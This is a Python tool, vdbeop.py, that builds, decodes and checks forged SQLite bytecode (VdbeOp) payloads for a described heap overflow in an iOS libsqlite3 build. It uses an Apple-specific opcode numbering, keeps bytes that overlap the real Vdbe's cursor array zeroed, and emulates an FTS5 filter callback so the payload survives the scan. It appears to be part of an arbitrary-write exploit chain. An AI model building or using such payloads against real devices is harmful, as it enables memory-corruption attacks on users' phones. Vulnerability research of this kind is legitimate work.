#!/usr/bin/env python3
"""vdbeop.py - VdbeOp (40-byte) assembler / decoder / validator with a selectable
opcode numbering: 'vanilla' (SQLite 3.54.0 amalgamation, lab harnesses) or
'apple' (iOS 27.3 libsqlite3.dylib, sha256 9e269802...).

Why two numberings: the Apple build inserts its own opcode (IfNotOpen at index
25) and permutes several others (142 names have a different index).  On device
the vanilla numbers are wrong: vanilla 101 is decoded as ReadCookie and 71 as
HaltIfNull (see agents/blueprint-root/RAPPORT.md §0 and out/ops_diff.txt here).

Tables are bundled as TSV files in ./out (decoded from the real dylib by
extract_ops.py and from the 3.54.0 amalgamation); nothing external is needed
at run time.

Layout (SQLite 3.54.0, SQLITE_ENABLE_STMT_SCANSTATUS):
  u8 opcode; i8 p4type; u16 p5; i32 p1; i32 p2; i32 p3; u64 p4; u64 nExec; u64 nCycle
  = 40 bytes  (nExec/nCycle are scan-status counters, zero in a forged payload)

Payload of the fce5d43893 overflow (bin 1024): 901 bytes placed at aOp+0 of the
Vdbe `ty_idx`; slot i is at offset 40*i; bytes 864..887 overlap apCsr[0..2] of
the real Vdbe and must stay zero (so slot 21 must never be executed: its nExec
counter starts at 864).
"""
import argparse
import os
import struct
import sys

OP_SIZE = 40
PAYLOAD_SIZE = 901
APCSR_OFF = 864          # bytes 864..887 = apCsr[0..2] of the real Vdbe
APCSR_LEN = 24
MAX_STATIC_SLOTS = 21    # slots 0..20 executable (slot 21's nExec overlaps apCsr)

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "out")
APPLE_TSV = os.path.join(OUT, "apple_ops.tsv")
VANILLA_TSV = os.path.join(OUT, "vanilla_ops.tsv")
APPLE_HANDLERS_TSV = os.path.join(OUT, "apple_handlers.tsv")

# SQLite 3.54.0 constants used by the payloads (unchanged by Apple)
P4_STATIC = -1
P4_DYNAMIC = -7
P4_INT32 = -3
P4_NOTUSED = 0


def bswap32(v):
    """OP_SetCookie P3 is written big-endian into aData; the assembler field is
    stored little-endian, so store byte-swapped."""
    return int.from_bytes((v & 0xFFFFFFFF).to_bytes(4, "big"), "little")


def s32(v):
    """Signed 32-bit reading of a raw field value."""
    v &= 0xFFFFFFFF
    return v - (1 << 32) if v & 0x80000000 else v


class Table:
    """Opcode table for one numbering."""

    def __init__(self, nums, entries, handlers=None):
        # entries: list of (idx, name)
        self.nums = nums
        self.by_code = {}
        self.by_name = {}
        for idx, name in entries:
            if name in self.by_name:
                raise ValueError("duplicate opcode name %r in %s table" % (name, nums))
            if idx in self.by_code:
                raise ValueError("duplicate opcode index %d in %s table" % (idx, nums))
            self.by_code[idx] = name
            self.by_name[name] = idx
        self.handlers = handlers or {}

    def __len__(self):
        return len(self.by_code)

    def code(self, name):
        if isinstance(name, int):
            return name
        try:
            return self.by_name[name]
        except KeyError:
            raise KeyError("opcode %r not in the %s table (%d names)" % (name, self.nums, len(self)))

    def name(self, code):
        return self.by_code.get(code)

    def handler(self, code):
        return self.handlers.get(code)


def _read_tsv(path):
    out = []
    with open(path, "r") as f:
        for line in f:
            line = line.rstrip("\n")
            if not line or line.startswith("#"):
                continue
            parts = line.split("\t")
            out.append((int(parts[0]), parts[1]))
    return out


def _read_handlers(path):
    h = {}
    if not os.path.exists(path):
        return h
    with open(path, "r") as f:
        for line in f:
            line = line.rstrip("\n")
            if not line or line.startswith("#"):
                continue
            p = line.split("\t")
            if len(p) >= 3 and p[2]:
                h[int(p[0])] = int(p[2], 16)
    return h


def load_table(nums="apple"):
    """Load the bundled table ('apple' or 'vanilla')."""
    if nums == "apple":
        return Table("apple", _read_tsv(APPLE_TSV), _read_handlers(APPLE_HANDLERS_TSV))
    if nums == "vanilla":
        return Table("vanilla", _read_tsv(VANILLA_TSV))
    raise ValueError("nums must be 'apple' or 'vanilla', got %r" % (nums,))


# ---------------------------------------------------------------------------
# assemble
# ---------------------------------------------------------------------------
def op(tbl, name, p1=0, p2=0, p3=0, p4type=P4_NOTUSED, p4=0, p5=0):
    """Assemble one 40-byte VdbeOp.  `tbl` is a Table or 'apple'/'vanilla'."""
    if not isinstance(tbl, Table):
        tbl = load_table(tbl)
    code = tbl.code(name)
    b = bytearray(OP_SIZE)
    b[0] = code & 0xFF
    struct.pack_into("<b", b, 1, int(p4type))
    struct.pack_into("<H", b, 2, int(p5) & 0xFFFF)
    struct.pack_into("<I", b, 4, int(p1) & 0xFFFFFFFF)
    struct.pack_into("<I", b, 8, int(p2) & 0xFFFFFFFF)
    struct.pack_into("<I", b, 12, int(p3) & 0xFFFFFFFF)
    struct.pack_into("<Q", b, 16, int(p4) & ((1 << 64) - 1))
    return bytes(b)


def make_payload(ops, size=PAYLOAD_SIZE):
    """Place 40-byte ops at slots 0,1,...; zero elsewhere; force apCsr = 0.

    Identical semantics to agents/arb-write/mkprog.make_payload (the last
    partial slot is truncated, the tail is zero, bytes 864..887 zeroed).
    """
    pay = bytearray(size)
    for i, o in enumerate(ops):
        off = i * OP_SIZE
        if off + OP_SIZE > size:
            o = o[:size - off]
        pay[off:off + len(o)] = o
        if off + OP_SIZE >= size:
            break
    if size >= APCSR_OFF + APCSR_LEN:
        pay[APCSR_OFF:APCSR_OFF + APCSR_LEN] = b"\x00" * APCSR_LEN
    return bytes(pay)


# ---------------------------------------------------------------------------
# decode / validate
# ---------------------------------------------------------------------------
def decode_slot(buf, off=0):
    """Decode one VdbeOp at offset `off` of buf (needs >= 40 bytes)."""
    if len(buf) - off < OP_SIZE:
        raise ValueError("slot at offset %d: only %d bytes" % (off, len(buf) - off))
    code, p4type, p5, p1, p2, p3, p4, nExec, nCycle = struct.unpack_from("<BbHIIIQQQ", buf, off)
    # p1/p2/p3/p4 are kept as raw unsigned field values; use s32() for the
    # signed C `int` reading (OP_SetCookie P2 is a signed index, P3 a raw dword).
    return {"opcode": code, "p4type": p4type, "p5": p5, "p1": p1, "p2": p2, "p3": p3,
            "p4": p4, "nExec": nExec, "nCycle": nCycle}


def decode_payload(payload, tbl=None):
    """Decode every slot that fits completely in `payload` (slot 0..21 for 901)."""
    if tbl is not None and not isinstance(tbl, Table):
        tbl = load_table(tbl)
    slots = []
    for i in range(len(payload) // OP_SIZE):
        off = i * OP_SIZE
        d = decode_slot(payload, off)
        d["slot"] = i
        d["offset"] = off
        d["name"] = tbl.name(d["opcode"]) if tbl is not None else None
        d["zero"] = payload[off:off + OP_SIZE] == b"\x00" * OP_SIZE
        slots.append(d)
    return slots


def validate_payload(payload, tbl, expected=None, size=PAYLOAD_SIZE, verbose=False):
    """Check a forged VdbeOp payload.  Returns (ok, problems, slots).

    Checks:
      - size == `size` (default 901)
      - bytes 864..887 (apCsr[0..2]) are all zero
      - every complete slot's opcode byte has a name in `tbl`
      - if `expected` is given: first len(expected) slots match it exactly
        (each expected is a dict with 'name' and optional p1,p2,p3,p4type,p4,p5;
         a missing name key means "the same raw opcode byte as opcode")
    """
    problems = []
    slots = decode_payload(payload, tbl)
    if len(payload) != size:
        problems.append("size %d != %d" % (len(payload), size))
    if len(payload) >= APCSR_OFF + APCSR_LEN:
        nz = [(i, payload[APCSR_OFF + i]) for i in range(APCSR_LEN) if payload[APCSR_OFF + i]]
        if nz:
            problems.append("apCsr bytes 864..887 not zero (%d non-zero bytes: %s...)"
                            % (len(nz), nz[:4]))
    for d in slots:
        if d["name"] is None:
            problems.append("slot %d: opcode %d has no name in the %s table"
                            % (d["slot"], d["opcode"], tbl.nums))
    if expected is not None:
        if len(slots) < len(expected):
            problems.append("only %d complete slots, expected >= %d" % (len(slots), len(expected)))
        for i, exp in enumerate(expected[:len(slots)]):
            got = slots[i]
            if "name" in exp:
                want = tbl.code(exp["name"])
                if got["opcode"] != want:
                    problems.append("slot %d: opcode %d (%s) != expected %s (%d)"
                                    % (i, got["opcode"], got["name"], exp["name"], want))
            for k in ("p1", "p2", "p3", "p4type", "p4", "p5"):
                if k in exp and got[k] != exp[k]:
                    problems.append("slot %d (%s): %s=%#x != expected %#x"
                                    % (i, got["name"], k, got[k], exp[k]))
    return (len(problems) == 0), problems, slots


# ---------------------------------------------------------------------------
# fts5PoslistFilterCallback framing emulation (copy of agents/arb-write/mkprog.py)
# ---------------------------------------------------------------------------
def simulate_filter(chunk, nchunk, est=1, colset0=True):
    """Emulate fts5PoslistFilterCallback (SQLite 3.54.0) on `chunk` with
    nChunk = nchunk.  Returns (out_bytes, final_eState)."""
    p = bytes(chunk)
    out = bytearray()
    i = 0
    iStart = 0
    if est == 2:
        v = 0
        while i < len(p):
            c = p[i]; i += 1
            v = (v << 7) | (c & 0x7F)
            if not (c & 0x80):
                break
        if colset0 and v == 0:
            est = 1; out += b'\x01'
        else:
            est = 0
    while True:
        while i < nchunk and p[i] != 0x01:
            iEnd = i + 9
            while p[i] & 0x80 and i + 1 < iEnd:
                i += 1
            i += 1
        if est:
            out += p[iStart:i]
        if i < nchunk:
            iStart = i
            i += 1
            if i >= nchunk:
                est = 2
            else:
                v = 0
                start = i
                while i < len(p):
                    c = p[i]; i += 1
                    v = (v << 7) | (c & 0x7F)
                    if not (c & 0x80):
                        break
                est = 1 if (colset0 and v == 0) else 0
                if est:
                    out += p[iStart:i]
                    iStart = i
        if not (i < nchunk):
            break
    return bytes(out), est


def check_framing(payload):
    """True if the payload passes the fts5PoslistFilterCallback scan unchanged."""
    out, est = simulate_filter(payload, len(payload), 1)
    return out == payload, est, out


# ---------------------------------------------------------------------------
# pretty printing
# ---------------------------------------------------------------------------
def fmt_slot(d, tbl=None):
    if d.get("zero"):
        return "slot %2d @%3d: (zero filler - opcode 0 by table, never executed after Halt)" % (
            d["slot"], d["offset"])
    nm = d.get("name")
    if nm is None and tbl is not None:
        nm = tbl.name(d["opcode"])
    h = ""
    if tbl is not None and d.get("name") and tbl.handler(d["opcode"]) is not None:
        h = " handler=0x%x" % tbl.handler(d["opcode"])
    return ("slot %2d @%3d: op=%3d %-9s p1=%d p2=%d p3=0x%08x p4type=%d p4=0x%x p5=0x%x%s"
            % (d["slot"], d["offset"], d["opcode"], nm or "?", s32(d["p1"]), s32(d["p2"]),
               d["p3"] & 0xFFFFFFFF, d["p4type"], d["p4"], d["p5"], h))


def main():
    ap = argparse.ArgumentParser(description="VdbeOp assembler/decoder (vanilla or Apple numbering)")
    ap.add_argument("payload", nargs="?", help="payload .bin to decode")
    ap.add_argument("--nums", choices=("apple", "vanilla"), default="apple")
    a = ap.parse_args()
    tbl = load_table(a.nums)
    print("%s table: %d names" % (a.nums, len(tbl)))
    if not a.payload:
        return 0
    pay = open(a.payload, "rb").read()
    ok, problems, slots = validate_payload(pay, tbl)
    okf, est, out = check_framing(pay)
    for d in slots:
        print(fmt_slot(d, tbl))
    print("size=%d slots=%d framing=%s" % (len(pay), len(slots), okf))
    for p in problems:
        print("PROBLEM:", p)
    print("VALID" if ok else "INVALID")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
